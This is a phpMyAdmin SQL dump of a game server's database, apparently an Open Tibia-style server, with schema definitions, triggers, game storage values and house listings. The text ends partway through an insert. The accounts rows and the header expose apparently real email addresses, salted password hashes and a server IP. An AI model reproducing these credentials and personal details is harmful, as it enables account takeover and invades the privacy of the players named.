-- phpMyAdmin SQL Dump
-- version 5.2.3
-- https://www.phpmyadmin.net/
--
-- Host: 51.68.44.22
-- Generation Time: Feb 01, 2026 at 01:36 PM
-- Server version: 10.11.13-MariaDB-0ubuntu0.24.04.1
-- PHP Version: 7.4.33

SET SQL_MODE = "NO_AUTO_VALUE_ON_ZERO";
START TRANSACTION;
SET time_zone = "+00:00";


/*!40101 SET @OLD_CHARACTER_SET_CLIENT=@@CHARACTER_SET_CLIENT */;
/*!40101 SET @OLD_CHARACTER_SET_RESULTS=@@CHARACTER_SET_RESULTS */;
/*!40101 SET @OLD_COLLATION_CONNECTION=@@COLLATION_CONNECTION */;
/*!40101 SET NAMES utf8mb4 */;

--
-- Database: `lisca`
--

-- --------------------------------------------------------

--
-- Table structure for table `accounts`
--

CREATE TABLE `accounts` (
  `id` int(11) NOT NULL,
  `name` varchar(32) NOT NULL DEFAULT '',
  `password` varchar(255) NOT NULL,
  `salt` varchar(40) NOT NULL DEFAULT '',
  `premdays` int(11) NOT NULL DEFAULT 0,
  `lastday` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `email` varchar(255) NOT NULL DEFAULT '',
  `key` varchar(64) NOT NULL DEFAULT '',
  `blocked` tinyint(1) NOT NULL DEFAULT 0 COMMENT 'internal usage',
  `warnings` int(11) NOT NULL DEFAULT 0,
  `group_id` int(11) NOT NULL DEFAULT 1,
  `created` int(11) NOT NULL DEFAULT 0,
  `rlname` varchar(255) NOT NULL DEFAULT '',
  `location` varchar(255) NOT NULL DEFAULT '',
  `country` varchar(3) NOT NULL DEFAULT '',
  `web_lastlogin` int(11) NOT NULL DEFAULT 0,
  `web_flags` int(11) NOT NULL DEFAULT 0,
  `email_hash` varchar(32) NOT NULL DEFAULT '',
  `email_new` varchar(255) NOT NULL DEFAULT '',
  `email_new_time` int(11) NOT NULL DEFAULT 0,
  `email_code` varchar(255) NOT NULL DEFAULT '',
  `email_next` int(11) NOT NULL DEFAULT 0,
  `premium_points` int(11) NOT NULL DEFAULT 0,
  `email_verified` tinyint(1) NOT NULL DEFAULT 0,
  `vote` int(11) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

--
-- Dumping data for table `accounts`
--

INSERT INTO `accounts` (`id`, `name`, `password`, `salt`, `premdays`, `lastday`, `email`, `key`, `blocked`, `warnings`, `group_id`, `created`, `rlname`, `location`, `country`, `web_lastlogin`, `web_flags`, `email_hash`, `email_new`, `email_new_time`, `email_code`, `email_next`, `premium_points`, `email_verified`, `vote`) VALUES
(1, 'mesa', 'cf25972e0a9559293cbef1cdd0282be690f50b81', 'L69WKN2WSY', 0, 0, 'Mahmoudsamygad1050@gmail.com', '', 0, 0, 6, 1769880385, '', '', 'eg', 1769948657, 3, '', '', 0, '', 0, 0, 0, 0),
(3, 'tarboshy', 'c5c40c719469bee36288e62a2d849caeab16c6be', 'WF3GMJUQB9', 0, 0, 'mohamedrefaat148@gmail.com', '0', 0, 0, 1, 0, '', '', 'se', 0, 0, '', '', 0, '', 0, 0, 1, 0);

--
-- Triggers `accounts`
--
DELIMITER $$
CREATE TRIGGER `ondelete_accounts` BEFORE DELETE ON `accounts` FOR EACH ROW BEGIN
	DELETE FROM `bans` WHERE `type` IN (3, 4) AND `value` = OLD.`id`;
END
$$
DELIMITER ;

-- --------------------------------------------------------

--
-- Table structure for table `account_storage`
--

CREATE TABLE `account_storage` (
  `account_id` int(11) NOT NULL DEFAULT 0,
  `key` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `value` varchar(255) NOT NULL DEFAULT '0'
) ENGINE=MyISAM DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `account_viplist`
--

CREATE TABLE `account_viplist` (
  `account_id` int(11) NOT NULL,
  `world_id` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `player_id` int(11) NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `auction_system`
--

CREATE TABLE `auction_system` (
  `id` int(11) NOT NULL,
  `player` int(11) DEFAULT NULL,
  `item_id` int(11) DEFAULT NULL,
  `item_name` varchar(255) DEFAULT NULL,
  `count` int(11) DEFAULT NULL,
  `cost` int(11) DEFAULT NULL,
  `date` int(11) DEFAULT NULL
) ENGINE=MyISAM DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `auction_system_g`
--

CREATE TABLE `auction_system_g` (
  `id` int(11) NOT NULL,
  `player` int(11) DEFAULT NULL,
  `item_id` int(11) DEFAULT NULL,
  `item_name` varchar(255) DEFAULT NULL,
  `count` int(11) DEFAULT NULL,
  `cost` int(11) DEFAULT NULL,
  `date` int(11) DEFAULT NULL
) ENGINE=MyISAM DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `bans`
--

CREATE TABLE `bans` (
  `id` int(10) UNSIGNED NOT NULL,
  `type` tinyint(1) NOT NULL COMMENT '1 - ip, 2 - player, 3 - account, 4 - notation',
  `value` int(10) UNSIGNED NOT NULL COMMENT 'ip - ip address, player - player_id, account - account_id, notation - account_id',
  `param` int(10) UNSIGNED NOT NULL COMMENT 'ip - mask, player - type (1 - report, 2 - lock, 3 - ban), account - player, notation - player',
  `active` tinyint(1) NOT NULL DEFAULT 1,
  `expires` int(11) NOT NULL DEFAULT -1,
  `added` int(10) UNSIGNED NOT NULL,
  `admin_id` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `comment` text NOT NULL,
  `reason` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `action` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `statement` varchar(255) NOT NULL DEFAULT ''
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `cams`
--

CREATE TABLE `cams` (
  `account_id` int(11) NOT NULL,
  `player_id` int(11) NOT NULL,
  `player_name` varchar(64) NOT NULL,
  `duration` int(11) NOT NULL DEFAULT 0,
  `hash` varchar(32) NOT NULL,
  `directory` varchar(16) NOT NULL DEFAULT '',
  `filename` varchar(64) NOT NULL,
  `visible` tinyint(1) NOT NULL DEFAULT 0,
  `access` tinyint(1) NOT NULL DEFAULT 0,
  `started` datetime DEFAULT NULL,
  `ended` datetime DEFAULT NULL,
  `parsed` datetime DEFAULT NULL
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `characters_market`
--

CREATE TABLE `characters_market` (
  `id` int(11) NOT NULL,
  `name` varchar(40) NOT NULL,
  `vocation` int(11) NOT NULL,
  `price` int(11) NOT NULL,
  `status` varchar(40) NOT NULL,
  `oldid` varchar(40) NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `crypto_payments`
--

CREATE TABLE `crypto_payments` (
  `paymentID` int(10) UNSIGNED NOT NULL,
  `boxID` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `boxType` enum('paymentbox','captchabox') NOT NULL,
  `orderID` varchar(50) NOT NULL DEFAULT '',
  `userID` varchar(50) NOT NULL DEFAULT '',
  `countryID` varchar(3) NOT NULL DEFAULT '',
  `coinLabel` varchar(6) NOT NULL DEFAULT '',
  `amount` double(20,8) NOT NULL DEFAULT 0.00000000,
  `amountUSD` double(20,8) NOT NULL DEFAULT 0.00000000,
  `unrecognised` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `addr` varchar(34) NOT NULL DEFAULT '',
  `txID` char(64) NOT NULL DEFAULT '',
  `txDate` datetime DEFAULT NULL,
  `txConfirmed` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `txCheckDate` datetime DEFAULT NULL,
  `processed` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `processedDate` datetime DEFAULT NULL,
  `recordCreated` datetime DEFAULT NULL
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci ROW_FORMAT=DYNAMIC;

-- --------------------------------------------------------

--
-- Table structure for table `donations`
--

CREATE TABLE `donations` (
  `id` int(11) NOT NULL,
  `log_time` datetime NOT NULL,
  `log_date` date NOT NULL,
  `log_accountId` int(11) NOT NULL,
  `log_email` varchar(255) NOT NULL,
  `log_amount` decimal(10,2) NOT NULL,
  `log_currency` varchar(10) NOT NULL,
  `log_fees` decimal(10,2) NOT NULL,
  `log_receiving_email` varchar(255) NOT NULL,
  `log_status` varchar(50) NOT NULL,
  `log_ip` varchar(50) NOT NULL,
  `log_receive_email` varchar(255) NOT NULL,
  `log_status_account_sender` varchar(50) NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `donation_rewards`
--

CREATE TABLE `donation_rewards` (
  `amount` decimal(10,2) NOT NULL,
  `points` int(11) NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb3 COLLATE=utf8mb3_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `environment_killers`
--

CREATE TABLE `environment_killers` (
  `kill_id` int(11) NOT NULL,
  `name` varchar(255) NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `global_storage`
--

CREATE TABLE `global_storage` (
  `key` varchar(32) NOT NULL,
  `world_id` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `value` text NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

--
-- Dumping data for table `global_storage`
--

INSERT INTO `global_storage` (`key`, `world_id`, `value`) VALUES
('10002', 0, '0'),
('13740', 0, '0'),
('137430', 0, '0'),
('137431', 0, '0'),
('137432', 0, '0'),
('137433', 0, '0'),
('137434', 0, '0'),
('137435', 0, '0'),
('137436', 0, '0'),
('137437', 0, '0'),
('137438', 0, '0'),
('137439', 0, '0'),
('137440', 0, '0'),
('137441', 0, '0'),
('13750', 0, '0'),
('13751', 0, '10'),
('13752', 0, '0'),
('13753', 0, '0'),
('17561', 0, '0'),
('17571', 0, 'demon skeleton'),
('17572', 0, '17'),
('17573', 0, '22'),
('431011', 0, '0'),
('431012', 0, '0'),
('431013', 0, '0'),
('431014', 0, '0'),
('431015', 0, '0'),
('431016', 0, '0'),
('431017', 0, '0'),
('431018', 0, '0'),
('431019', 0, '0'),
('431020', 0, '0'),
('431021', 0, '0'),
('431022', 0, '0'),
('431023', 0, '0'),
('431024', 0, '0'),
('431025', 0, '0'),
('431026', 0, '0'),
('431027', 0, '0'),
('431028', 0, '0'),
('431029', 0, '0'),
('431030', 0, '0'),
('431031', 0, '0'),
('431032', 0, '0'),
('431033', 0, '0'),
('431034', 0, '0'),
('431035', 0, '0'),
('431036', 0, '0'),
('431037', 0, '0'),
('431038', 0, '0'),
('431039', 0, '0'),
('431040', 0, '0'),
('431041', 0, '0'),
('431050', 0, '0'),
('431051', 0, '0'),
('431052', 0, '0'),
('431053', 0, '0'),
('431060', 0, '0'),
('431061', 0, '0'),
('431062', 0, '0'),
('431063', 0, '0');

-- --------------------------------------------------------

--
-- Table structure for table `guilds`
--

CREATE TABLE `guilds` (
  `id` int(11) NOT NULL,
  `world_id` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `name` varchar(255) NOT NULL,
  `ownerid` int(11) NOT NULL,
  `creationdata` int(11) NOT NULL,
  `checkdata` int(11) NOT NULL DEFAULT 0,
  `motd` varchar(255) NOT NULL DEFAULT '',
  `balance` bigint(20) UNSIGNED NOT NULL DEFAULT 0,
  `description` text DEFAULT NULL,
  `logo_name` varchar(255) NOT NULL DEFAULT 'default.gif'
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

--
-- Triggers `guilds`
--
DELIMITER $$
CREATE TRIGGER `oncreate_guilds` AFTER INSERT ON `guilds` FOR EACH ROW BEGIN
	INSERT INTO `guild_ranks` (`name`, `level`, `guild_id`) VALUES ('Leader', 3, NEW.`id`);
	INSERT INTO `guild_ranks` (`name`, `level`, `guild_id`) VALUES ('Vice-Leader', 2, NEW.`id`);
	INSERT INTO `guild_ranks` (`name`, `level`, `guild_id`) VALUES ('Member', 1, NEW.`id`);
END
$$
DELIMITER ;
DELIMITER $$
CREATE TRIGGER `ondelete_guilds` BEFORE DELETE ON `guilds` FOR EACH ROW BEGIN
	UPDATE `players` SET `guildnick` = '', `rank_id` = 0 WHERE `rank_id` IN (SELECT `id` FROM `guild_ranks` WHERE `guild_id` = OLD.`id`);
END
$$
DELIMITER ;

-- --------------------------------------------------------

--
-- Table structure for table `guild_invites`
--

CREATE TABLE `guild_invites` (
  `player_id` int(11) NOT NULL DEFAULT 0,
  `guild_id` int(11) NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `guild_kills`
--

CREATE TABLE `guild_kills` (
  `id` int(11) NOT NULL,
  `guild_id` int(11) NOT NULL,
  `war_id` int(11) NOT NULL,
  `death_id` int(11) NOT NULL
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `guild_ranks`
--

CREATE TABLE `guild_ranks` (
  `id` int(11) NOT NULL,
  `guild_id` int(11) NOT NULL,
  `name` varchar(255) NOT NULL,
  `level` int(11) NOT NULL COMMENT '1 - leader, 2 - vice leader, 3 - member'
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `guild_wars`
--

CREATE TABLE `guild_wars` (
  `id` int(11) NOT NULL,
  `guild_id` int(11) NOT NULL,
  `enemy_id` int(11) NOT NULL,
  `begin` bigint(20) NOT NULL DEFAULT 0,
  `end` bigint(20) NOT NULL DEFAULT 0,
  `frags` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `payment` bigint(20) UNSIGNED NOT NULL DEFAULT 0,
  `guild_kills` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `enemy_kills` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `status` tinyint(3) UNSIGNED NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

-- --------------------------------------------------------

--
-- Table structure for table `houses`
--

CREATE TABLE `houses` (
  `id` int(10) UNSIGNED NOT NULL,
  `world_id` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `owner` int(11) NOT NULL,
  `paid` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `warnings` int(11) NOT NULL DEFAULT 0,
  `lastwarning` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `name` varchar(255) NOT NULL,
  `town` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `size` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `price` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `rent` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `doors` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `beds` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `tiles` int(10) UNSIGNED NOT NULL DEFAULT 0,
  `guild` tinyint(3) UNSIGNED NOT NULL DEFAULT 0,
  `clear` tinyint(3) UNSIGNED NOT NULL DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=latin1 COLLATE=latin1_swedish_ci;

--
-- Dumping data for table `houses`
--

INSERT INTO `houses` (`id`, `world_id`, `owner`, `paid`, `warnings`, `lastwarning`, `name`, `town`, `size`, `price`, `rent`, `doors`, `beds`, `tiles`, `guild`, `clear`) VALUES
(1, 0, 0, 0, 0, 0, 'Fernas House #1', 1, 93, 9400000, 0, 1, 1, 99, 0, 0),
(2, 0, 0, 0, 0, 0, 'Fernas House #2', 1, 93, 9400000, 0, 1, 1, 99, 0, 0),
(3, 0, 0, 0, 0, 0, 'Fernas House #3', 1, 46, 4700000, 0, 1, 1, 55, 0, 0),
(4, 0, 0, 0, 0, 0, 'Fernas House #4', 1, 46, 4700000, 0, 1, 1, 62, 0, 0),
(5, 0, 0, 0, 0, 0, 'Fernas House #5', 1, 40, 4100000, 0, 1, 1, 49, 0, 0),
(6, 0, 0, 0, 0, 0, 'Fernas House #6', 1, 28, 2900000, 0, 1, 1, 47, 0, 0),
(7, 0, 0, 0, 0, 0, 'Fernas House #7', 1, 61, 6200000, 0, 1, 1, 72, 0, 0),
(9, 0, 0, 0, 0, 0, 'Fernas House #9', 1, 77, 7800000, 0, 2, 1, 91, 0, 0),
(10, 0, 0, 0, 0, 0, 'Fernas House #10', 1, 82, 8300000, 0, 1, 1, 91, 0, 0),
(11, 0, 0, 0, 0, 0, 'Fernas House #11', 1, 65, 6600000, 0, 2, 1, 87, 0, 0),
(12, 0, 0, 0, 0, 0, 'Fernas House #12', 1, 63, 6500000, 0, 2, 2, 87, 0, 0),
(13, 0, 0, 0, 0, 0, 'Fernas House #13', 1, 62, 6300000, 0, 3, 1, 81, 0, 0),
(14, 0, 0, 0, 0, 0, 'Fernas House #14', 1, 58, 5900000, 0, 1, 1, 65, 0, 0),
(15, 0, 0, 0, 0, 0, 'Fernas House #15', 1, 58, 5900000, 0, 1, 1, 64, 0, 0),
(16, 0, 0, 0, 0, 0, 'Fernas House #16', 1, 41, 4300000, 0, 1, 2, 60, 0, 0),
(17, 0, 0, 0, 0, 0, 'Fernas House #17', 1, 41, 4300000, 0, 1, 2, 66, 0, 0),
(18, 0, 0, 0, 0, 0, 'Fernas House #18', 1, 30, 3100000, 0, 1, 1, 40, 0, 0),
(19, 0, 0, 0, 0, 0, 'Fernas House #19', 1, 30, 3100000, 0, 1, 1, 40, 0, 0),
(20, 0, 0, 0, 0, 0, 'Fernas House #20', 1, 37, 3800000, 0, 1, 1, 43, 0, 0),
(21, 0, 0, 0, 0, 0, 'Fernas House #21', 1, 36, 3600000, 0, 1, 0, 41, 0, 0),
(22, 0, 0, 0, 0, 0, 'Fernas House #22', 1, 72, 7300000, 0, 1, 1, 108, 0, 0),
(23, 0, 0, 0, 0, 0, 'Fernas House #23', 1, 56, 5700000, 0, 1, 1, 64, 0, 0),
(24, 0, 0, 0, 0, 0, 'Fernas House #24', 1, 59, 6100000, 0, 1, 2, 75, 0, 0),
(25, 0, 0, 0, 0, 0, 'Fernas House #25', 1, 119, 12100000, 0, 3, 2, 151, 0, 0),
(26, 0, 0, 0, 0, 0, 'Fernas House #26', 1, 99, 10200000, 0, 3, 3, 137, 0, 0),
(27, 0, 0, 0, 0, 0, 'Fernas House #27', 1, 76, 7800000, 0, 2, 2, 95, 0, 0),
(28, 0, 0, 0, 0, 0, 'Fernas House #28', 1, 42, 4300000, 0, 1, 1, 57, 0, 0),
(29, 0, 0, 0, 0, 0, 'Fernas House #29', 1, 42, 4300000, 0, 1, 1, 70, 0, 0),
(30, 0, 0, 0, 0, 0, 'Fernas House #30', 1, 42, 4300000, 0, 1, 1, 72, 0, 0),
(31, 0, 0, 0, 0, 0, 'Fernas House #31', 1, 51, 5200000, 0, 1, 1, 60, 0, 0),
(32, 0, 0, 0, 0, 0, 'Fernas House #32', 1, 49, 5000000, 0, 1, 1, 64, 0, 0),
(33, 0, 0, 0, 0, 0, 'Fernas House #33', 1, 62, 6300000, 0, 1, 1, 83, 0, 0),
(34, 0, 0, 0, 0, 0, 'Fernas House #34', 1, 62, 6300000, 0, 1, 1, 81, 0, 0),
(35, 0, 0, 0, 0, 0, 'Fernas House #35', 1, 57, 5800000, 0, 1, 1, 80, 0, 0),
(36, 0, 0, 0, 0, 0, 'Fernas House #36', 1, 141, 14200000, 0, 1, 1, 153, 0, 0),
(37, 0, 0, 0, 0, 0, 'Fernas House #37', 1, 50, 5200000, 0, 1, 2, 63, 0, 0),
(38, 0, 0, 0, 0, 0, 'Fernas House #38', 1, 51, 5300000, 0, 1, 2, 70, 0, 0),
(39, 0, 0, 0, 0, 0, 'Fernas House #39', 1, 107, 10700000, 0, 1, 0, 121, 0, 0),
(40, 0, 0, 0, 0, 0, 'Fernas House #40', 1, 115, 12700000, 0, 12, 12, 197, 0, 0),
(41, 0, 0, 0, 0, 0, 'Fernas House #41', 1, 44, 4500000, 0, 2, 1, 53, 0, 0),
(42, 0, 0, 0, 0, 0, 'Fernas House #42', 1, 39, 4000000, 0, 2, 1, 56, 0, 0),
(43, 0, 0, 0, 0, 0, 'Fernas House #43', 1, 25, 2600000, 0, 1, 1, 31, 0, 0),
(44, 0, 0, 0, 0, 0, 'Fernas House #44', 1, 39, 4000000, 0, 1, 1, 60, 0, 0),
(45, 0, 0, 0, 0, 0, 'Fernas House #45', 1, 33, 3400000, 0, 1, 1, 39, 0, 0),
(46, 0, 0, 0, 0, 0, 'Fernas House #46', 1, 38, 3900000, 0, 1, 1, 46, 0, 0),
(47, 0, 0, 0, 0, 0, 'Fernas House #47', 1, 54, 5400000, 0, 1, 0, 57, 0, 0),
(48, 0, 0, 0, 0, 0, 'Fernas House #48', 1, 52, 5300000, 0, 1, 1, 63, 0, 0),
(49, 0, 0, 0, 0, 0, 'Fernas House #49', 1, 49, 5000000, 0, 2, 1, 64, 0, 0),
(50, 0, 0, 0, 0, 0, 'Fernas House #50', 1, 75, 7600000, 0, 2, 1, 99, 0, 0),
(51, 0, 0, 0, 0, 0, 'Fernas House #51', 1, 37, 3800000, 0, 1, 1, 48, 0, 0),
(52, 0, 0, 0, 0, 0, 'Fernas House #52', 1, 42, 4300000, 0, 2, 1, 52, 0, 0),
(53, 0, 0, 0, 0, 0, 'Fernas House #53', 1, 400, 40200000, 0, 7, 2, 489, 0, 0),
(54, 0, 0, 0, 0, 0, 'Fernas House #54', 1, 137, 13900000, 0, 4, 2, 175, 0, 0),
(55, 0, 0, 0, 0, 0, 'Fernas House #55', 1, 22, 2300000, 0, 1, 1, 27, 0, 0),
(56, 0, 0, 0, 0, 0, 'Fernas House #56', 1, 22, 2300000, 0, 1, 1, 28, 0, 0),
(57, 0, 0, 0, 0, 0, 'Fernas House #57', 1, 18, 1900000, 0, 1, 1, 24, 0, 0),
(58, 0, 0, 0, 0, 0, 'Fernas House #58', 1, 18, 1900000, 0, 1, 1, 24, 0, 0),
(59, 0, 0, 0, 0, 0, 'Fernas House #59', 1, 59, 6000000, 0, 3, 1, 81, 0, 0),
(60, 0, 0, 0, 0, 0, 'Fernas House #60', 1, 41, 4100000, 0, 2, 0, 60, 0, 0),
(61, 0, 0, 0, 0, 0, 'Fernas House #61', 1, 28, 2900000, 0, 1, 1, 34, 0, 0),
(62, 0, 0, 0, 0, 0, 'Fernas House #62', 1, 28, 2900000, 0, 1, 1, 34, 0, 0),
(63, 0, 0, 0, 0, 0, 'Fernas House #63', 1, 37, 3800000, 0, 2, 1, 51, 0, 0),
(64, 0, 0, 0, 0, 0, 'Fernas House #64', 1, 59, 5900000, 0, 1, 0, 95, 0, 0),
(65, 0, 0, 0, 0, 0, 'Fernas House #65', 1, 113, 11500000, 0, 3, 2, 142, 0, 0),
(66, 0, 0, 0, 0, 0, 'Fernas House #66', 1, 64, 6400000, 0, 2, 0, 86, 0, 0),
(67, 0, 0, 0, 0, 0, 'Fernas House #67', 1, 44, 4600000, 0, 2, 2, 72, 0, 0),
(68, 0, 0, 0, 0, 0, 'Fernas House #68', 1, 100, 10400000, 0, 3, 4, 145, 0, 0),
(69, 0, 0, 0, 0, 0, 'Fernas House #69', 1, 312, 32200000, 0, 3, 10, 467, 0, 0),
(70, 0, 0, 0, 0, 0, 'Fernas House #70', 1, 219, 22800000, 0, 10, 9, 349, 0, 0),
(71, 0, 0, 0, 0, 0, 'Fernas House #71', 1, 77, 7800000, 0, 1, 1, 89, 0, 0),
(72, 0, 0, 0, 0, 0, 'Fernas House #72', 1, 45, 4600000, 0, 1, 1, 56, 0, 0),
(73, 0, 0, 0, 0, 0, 'Fernas House #73', 1, 49, 5100000, 0, 1, 2, 61, 0, 0),
(74, 0, 0, 0, 0, 0, 'Fernas House #74', 1, 49, 5100000, 0, 1, 2, 64, 0, 0),
(75, 0, 0, 0, 0, 0, 'Fernas House #75', 1, 48, 5000000, 0, 1, 2, 61, 0, 0),
(76, 0, 0, 0, 0, 0, 'Fernas House #76', 1, 48, 5000000, 0, 1, 2, 62, 0, 0),
(77, 0, 0, 0, 0, 0, 'Fernas House #77', 1, 22, 2300000, 0, 1, 1, 30, 0, 0),
(78, 0, 0, 0, 0, 0, 'Fernas House #78', 1, 19, 2000000, 0, 1, 1, 28, 0, 0),
(79, 0, 0, 0, 0, 0, 'Fernas House #79', 1, 22, 2300000, 0, 1, 1, 32, 0, 0),
(80, 0, 0, 0, 0, 0, 'Fernas House #80', 1, 45, 4800000, 0, 2, 3, 60, 0, 0),
(81, 0, 0, 0, 0, 0, 'Fernas House #81', 1, 43, 4400000, 0, 1, 1, 53, 0, 0),
(82, 0, 0, 0, 0, 0, 'Fernas House #82', 1, 19, 2000000, 0, 1, 1, 27, 0, 0),
(83, 0, 0, 0, 0, 0, 'Fernas House #83', 1, 22, 2300000, 0, 1, 1, 32, 0, 0),
(84, 0, 0, 0, 0, 0, 'Fernas House #84', 1, 22, 2300000, 0, 1, 1, 32, 0, 0),
(85, 0, 0, 0, 0, 0, 'Fernas House #85', 1, 21, 2100000, 0, 1, 0, 28, 0, 0),
(86, 0, 0, 0, 0, 0, 'Fernas House #86', 1, 16, 1700000, 0, 1, 1, 25, 0, 0),
(87, 0, 0, 0, 0, 0, 'Fernas House #87', 1, 11, 1200000, 0, 1, 1, 22, 0, 0),
(88, 0, 0, 0, 0, 0, 'Fernas House #88', 1, 10, 1100000, 0, 1, 1, 17, 0, 0),
(89, 0, 0, 0, 0, 0, 'Fernas House #89', 1, 9, 1000000, 0, 1, 1, 21, 0, 0),
(90, 0, 0, 0, 0, 0, 'Fernas House #90', 1, 28, 2900000, 0, 1, 1, 36, 0, 0),
(91, 0, 0, 0, 0, 0, 'Fernas House #91', 1, 46, 4700000, 0, 3, 1, 73, 0, 0),
(92, 0, 0, 0, 0, 0, 'Fernas House #92', 1, 37, 3800000, 0, 1, 1, 46, 0, 0),
(93, 0, 0, 0, 0, 0, 'Fernas House #93', 1, 29, 3000000, 0, 2, 1, 44, 0, 0),
(94, 0, 0, 0, 0, 0, 'Fernas House #94', 1, 83, 8600000, 0, 3, 3, 109, 0, 0),
(95, 0, 0, 0, 0, 0, 'Fernas House #95', 1, 18, 1900000, 0, 1, 1, 23, 0, 0),
(96, 0, 0, 0, 0, 0, 'Fernas House #96', 1, 88, 8900000, 0, 2, 1, 117, 0, 0),
(98, 0, 0, 0, 0, 0, 'Fernas House #98', 1, 61, 6100000, 0, 1, 0, 78, 0, 0),
(99, 0, 0, 0, 0, 0, 'Fernas House #99', 1, 44, 4600000, 0, 3, 2, 69, 0, 0),
(100, 0, 0, 0, 0, 0, 'Fernas House #100', 1, 54, 5500000, 0, 2, 1, 78, 0, 0),
(101, 0, 0, 0, 0, 0, 'Fernas House #101', 1, 56, 5600000, 0, 1, 0, 74, 0, 0),
(102, 0, 0, 0, 0, 0, 'Fernas House #102', 1, 16, 1700000, 0, 1, 1, 23, 0, 0),
(103, 0, 0, 0, 0, 0, 'Fernas House #103', 1, 32, 3300000, 0, 2, 1, 44, 0, 0),
(104, 0, 0, 0, 0, 0, 'Fernas House #104', 1, 24, 2500000, 0, 2, 1, 41, 0, 0),
(105, 0, 0, 0, 0, 0, 'Fernas House #105', 1, 68, 6900000, 0, 1, 1, 78, 0, 0),
(106, 0, 0, 0, 0, 0, 'Fernas House #106', 1, 76, 7800000, 0, 2, 2, 105, 0, 0),
(107, 0, 0, 0, 0, 0, 'Fernas House #107', 1, 27, 2800000, 0, 2, 1, 38, 0, 0),
(108, 0, 0, 0, 0, 0, 'Fernas House #108', 1, 41, 4200000, 0, 2, 1, 53, 0, 0),
(109, 0, 0, 0, 0, 0, 'Fernas House #109', 1, 36, 3800000, 0, 1, 2, 47, 0, 0),
(110, 0, 0, 0, 0, 0, 'Fernas House #110', 1, 18, 1900000, 0, 1, 1, 29, 0, 0),
(111, 0, 0, 0, 0, 0, 'Fernas House #111', 1, 15, 1600000, 0, 1, 1, 20, 0, 0),
(112, 0, 0, 0, 0, 0, 'Fernas House #112', 1, 71, 7300000, 0, 2, 2, 92, 0, 0),
(113, 0, 0, 0, 0, 0, 'Fernas House #113', 1, 29, 3000000, 0, 1, 1, 45, 0, 0),
(114, 0, 0, 0, 0, 0, 'Fernas House #114', 1, 18, 1900000, 0, 1, 1, 25, 0, 0),
(115, 0, 0, 0, 0, 0, 'Fernas House #115', 1, 27, 2800000, 0, 1, 1, 34, 0, 0),
(116, 0, 0, 0, 0, 0, 'Fernas House #116', 1, 55, 5600000, 0, 1, 1, 69, 0, 0),
(117, 0, 0, 0, 0, 0, 'Fernas House #117', 1, 81, 8400000, 0, 3, 3, 109, 0, 0),
(118, 0, 0, 0, 0, 0, 'Fernas House #118', 1, 11, 1200000, 0, 1, 1, 20, 0, 0),
(119, 0, 0, 0, 0, 0, 'Fernas House #119', 1, 38, 3900000, 0, 1, 1, 49, 0, 0),
(459, 0, 0, 0, 0, 0, '', 0, 16, 1600000, 0, 1, 0, 31, 0, 0),
(460, 0, 0, 0, 0, 0, '', 0, 27, 2900000, 0, 1, 2, 42, 0, 0),
